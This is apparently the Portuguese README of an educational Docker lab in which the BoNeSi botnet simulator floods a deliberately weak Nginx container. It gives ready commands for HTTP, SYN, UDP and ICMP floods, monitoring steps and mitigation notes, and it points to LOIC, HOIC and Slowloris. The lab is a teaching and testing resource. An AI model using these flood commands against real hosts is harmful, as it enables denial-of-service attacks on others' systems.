# 🔴 CyberSim DDoS - Laboratório de Testes de Ataques Distribuídos

**🎯 Criado por:** [TaylorReis-lab](https://github.com/TaylorReis-lab)  
**⚡ Motor de Ataque:** [BoNeSi (Botnet Simulator)](https://github.com/Markus-Go/bonesi) por Markus-Go

---

## ⚠️ AVISO LEGAL

**Este projeto é EXCLUSIVAMENTE para fins EDUCACIONAIS e de PESQUISA em ambientes controlados.**

- ✅ Utilize APENAS em redes e sistemas que você possui ou tem autorização explícita
- ❌ NUNCA execute ataques contra sistemas públicos ou de terceiros
- ⚖️ O criador não se responsabiliza por uso indevido desta ferramenta

---

## 📋 Visão Geral

CyberSim DDoS é um laboratório completo para testes e aprendizado de ataques DDoS (Distributed Denial of Service). O projeto integra:

1. **Terminal BoNeSi Interativo** - Execute comandos de ataque em tempo real
2. **Containers Docker Isolados** - Ambiente seguro com alvo vulnerável (Nginx)
3. **Dashboard de Monitoramento** - Visualize ataques em tempo real
4. **Logs Detalhados** - Análise profunda de cada ataque executado
5. **Banco de Dados Vulnerável** - Demonstração de SQL Injection
6. **Documentação Completa** - Aprenda sobre vulnerabilidades e mitigação

---

## 🚀 Início Rápido

### Opção 1: Usar Terminal Simulado (Sem Docker)

```bash
# Instalar dependências
npm install

# Executar o projeto
npm run dev
```

Acesse `http://localhost:5173` e navegue até **Terminal BoNeSi** para executar comandos simulados.

### Opção 2: Ambiente Docker Completo (Ataques Reais)

#### 1️⃣ Iniciar os Containers

```bash
docker-compose up -d --build
```

Isso criará 3 containers:
- **ddos_target** (172.20.0.10) - Servidor Nginx vulnerável
- **ddos_attacker** (172.20.0.20) - Container com BoNeSi instalado
- **ddos_dashboard** (172.20.0.30) - Interface web

#### 2️⃣ Acessar o Container Atacante

```bash
docker exec -it ddos_attacker bash
```

#### 3️⃣ Executar Ataques Reais

```bash
# Navegar para o diretório do BoNeSi
cd /opt/bonesi

# HTTP Flood - 1000 req/s por 60 segundos
./bonesi -i bots.txt 172.20.0.10:80 -p http -r 1000 -t 60

# SYN Flood - 2000 pacotes/s por 60 segundos
./bonesi -i bots.txt 172.20.0.10:80 -p tcp -r 2000 -t 60

# UDP Flood - 1500 pacotes/s por 60 segundos
./bonesi -i bots.txt 172.20.0.10:80 -p udp -r 1500 -t 60

# ICMP Flood - 1000 pacotes/s por 60 segundos
./bonesi -i bots.txt 172.20.0.10 -p icmp -r 1000 -t 60
```

#### 4️⃣ Ou Usar o Script Interativo

```bash
/opt/attack.sh
```

Este script apresentará um menu para selecionar o tipo de ataque.

#### 5️⃣ Monitorar o Alvo

```bash
# Ver logs do servidor Nginx
docker exec -it ddos_target tail -f /var/log/nginx/access.log

# Ver status de conexões
docker exec -it ddos_target netstat -an | grep :80 | wc -l

# Monitoramento de recursos
docker stats ddos_target
```

---

## 🎯 Funcionalidades

### 1. Dashboard Principal
- Visualização em tempo real de ataques
- Gráficos de bandwidth e tráfego de rede
- Estatísticas de ataques bloqueados vs bem-sucedidos
- Tabela de logs ao vivo

### 2. Terminal BoNeSi (CMD Simulado)
- Interface estilo terminal para executar comandos
- Comandos disponíveis:
  - `help` - Lista todos os comandos
  - `attack <tipo> <ip>` - Executa ataque (http, syn, udp, icmp)
  - `status` - Ver status dos containers
  - `targets` - Listar alvos disponíveis
  - `logs` - Ver últimos logs
  - `cat <arquivo>` - Ver conteúdo de arquivos de config
  - `ls` - Listar arquivos
  - `clear` - Limpar terminal

### 3. Logs Detalhados
- Análise completa de cada ataque
- Informações técnicas:
  - IPs de origem e destino
  - Tipo de protocolo
  - Quantidade de pacotes enviados
  - Bytes transferidos
  - Taxa de erro
  - Bandwidth utilizado
  - Detalhes HTTP (método, user-agent, payload)
- Exportação para CSV
- Filtros por tipo de ataque e busca

### 4. Banco de Dados Vulnerável
- Simulação de SQL Injection
- Demonstração de bypass de autenticação
- Vazamento de dados (hashes MD5)
- Payloads de exemplo

### 5. Documentação
- Explicação de tipos de ataques DDoS
- Como funciona SQL Injection
- Estratégias de mitigação
- Best practices de segurança

---

## 🐳 Arquitetura Docker

```
┌─────────────────────────────────────────────────────┐
│                  REDE: 172.20.0.0/16                │
├─────────────────────────────────────────────────────┤
│                                                     │
│  ┌──────────────┐    ┌──────────────┐             │
│  │ ddos_target  │◄───│ ddos_attacker│             │
│  │ 172.20.0.10  │    │ 172.20.0.20  │             │
│  │   Nginx      │    │   BoNeSi     │             │
│  │  (ALVO)      │    │  (ATACANTE)  │             │
│  └──────────────┘    └──────────────┘             │
│         │                                           │
│         │                                           │
│  ┌──────────────┐                                  │
│  │ddos_dashboard│                                  │
│  │ 172.20.0.30  │                                  │
│  │   React UI   │                                  │
│  │  (MONITOR)   │                                  │
│  └──────────────┘                                  │
│                                                     │
└─────────────────────────────────────────────────────┘
```

---

## 📊 Tipos de Ataques Suportados

### HTTP Flood
```bash
./bonesi -i bots.txt 172.20.0.10:80 -p http -r 1000 -t 60
```
- **O que é**: Inunda o servidor com requisições HTTP GET
- **Impacto**: Esgota recursos da aplicação web
- **Mitigation**: Rate limiting, WAF, CDN

### SYN Flood
```bash
./bonesi -i bots.txt 172.20.0.10:80 -p tcp -r 2000 -t 60
```
- **O que é**: Explora o handshake TCP deixando conexões semi-abertas
- **Impacto**: Esgota a tabela de conexões do servidor
- **Mitigation**: SYN cookies, firewalls, limites de conexão

### UDP Flood
```bash
./bonesi -i bots.txt 172.20.0.10:53 -p udp -r 1500 -t 60
```
- **O que é**: Inunda portas UDP com pacotes aleatórios
- **Impacto**: Saturação de bandwidth
- **Mitigation**: Filtragem UDP, blackholing

### ICMP Flood (Ping of Death)
```bash
./bonesi -i bots.txt 172.20.0.10 -p icmp -r 1000 -t 60
```
- **O que é**: Inunda com pacotes ICMP Echo Request
- **Impacto**: Consome CPU e bandwidth
- **Mitigation**: Rate limiting ICMP, bloqueio de ping

---

## 🔧 Configuração Avançada

### Personalizar Arquivo de Bots

Edite `/opt/bonesi/bots.txt` no container atacante:

```bash
docker exec -it ddos_attacker bash
vi /opt/bonesi/bots.txt
```

Adicione IPs simulados (um por linha):
```
10.0.1.20
10.0.1.21
10.0.1.22
...
```

### Ajustar Resistência do Alvo

Edite `nginx.conf`:
```nginx
# Aumentar conexões simultâneas
worker_connections 8192;

# Rate limiting mais rígido
limit_req_zone $binary_remote_addr zone=one:10m rate=10r/s;
```

Reconstrua os containers:
```bash
docker-compose down
docker-compose up -d --build
```

---

## 📈 Monitoramento e Análise

### Verificar se o Servidor Caiu

```bash
# Teste de conectividade
curl http://172.20.0.10

# Se retornar erro 503 ou timeout, o ataque foi efetivo!
```

### Ver Carga do Servidor

```bash
docker stats ddos_target

# Observe CPU % e NETWORK I/O
```

### Analisar Logs em Tempo Real

```bash
# Logs de acesso (requisições recebidas)
docker exec -it ddos_target tail -f /var/log/nginx/access.log

# Logs de erro
docker exec -it ddos_target tail -f /var/log/nginx/error.log

# Monitor customizado
docker exec -it ddos_target cat /var/log/nginx/ddos_monitor.log
```

---

## 🛡️ Vulnerabilidades Intencionais

### Servidor Nginx (ddos_target)

O container do alvo está configurado com:

1. **Rate limiting baixo** - Aceita muitas conexões
2. **Sem proteção DDoS** - Nenhum sistema anti-DDoS
3. **Recursos limitados** - CPU e memória restritas
4. **Sem CDN** - Tráfego direto ao servidor
5. **Portas expostas** - 80 e 443 acessíveis

**Objetivo**: Demonstrar como um servidor mal configurado pode ser derrubado.

---

## 📚 Recursos de Aprendizado

### Artigos Recomendados
- [OWASP - DDoS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Denial_of_Service_Cheat_Sheet.html)
- [Cloudflare - What is a DDoS Attack?](https://www.cloudflare.com/learning/ddos/what-is-a-ddos-attack/)
- [NIST - Guide to DDoS Attacks](https://csrc.nist.gov/publications/detail/sp/800-61/rev-2/final)

### Ferramentas Similares
- [LOIC (Low Orbit Ion Cannon)](https://github.com/NewEraCracker/LOIC)
- [HOIC (High Orbit Ion Cannon)](https://sourceforge.net/projects/highorbitioncannon/)
- [Slowloris](https://github.com/gkbrk/slowloris)

---

## 🤝 Créditos

### Criador do Projeto
- **Nome**: TaylorReis-lab
- **GitHub**: [https://github.com/TaylorReis-lab](https://github.com/TaylorReis-lab)
- **Função**: Desenvolvimento do Dashboard, Terminal, Integração Docker

### Motor de Ataque DDoS
- **Ferramenta**: BoNeSi (Botnet Simulator)
- **Autor**: Markus-Go
- **Repositório**: [https://github.com/Markus-Go/bonesi](https://github.com/Markus-Go/bonesi)
- **Descrição**: Simulador de botnet escrito em C capaz de gerar tráfego DDoS realístico

---

## 📝 Licença

MIT License - Somente para fins educacionais.

**IMPORTANTE**: O uso desta ferramenta para ataques não autorizados é ILEGAL e pode resultar em processos criminais. Use apenas em ambientes controlados e autorizados.

---

## 🆘 Troubleshooting

### Container não inicia
```bash
# Ver logs
docker logs ddos_target
docker logs ddos_attacker

# Verificar rede
docker network inspect testnet
```

### BoNeSi não compila
```bash
# Recompilar manualmente
docker exec -it ddos_attacker bash
cd /opt/bonesi
make clean
cmake .
make
```

### Permissões negadas
```bash
# Executar como root
docker exec -u root -it ddos_attacker bash
```

### Dashboard não conecta
```bash
# Verificar se os containers estão na mesma rede
docker network inspect testnet

# Reconstruir dashboard
docker-compose up -d --build dashboard
```

---

## 📞 Suporte

Para dúvidas ou problemas:
1. Abra uma issue no GitHub
2. Entre em contato via GitHub: [TaylorReis-lab](https://github.com/TaylorReis-lab)

---

**⚠️ Lembre-se: Com grandes poderes vêm grandes responsabilidades. Use com ética!**
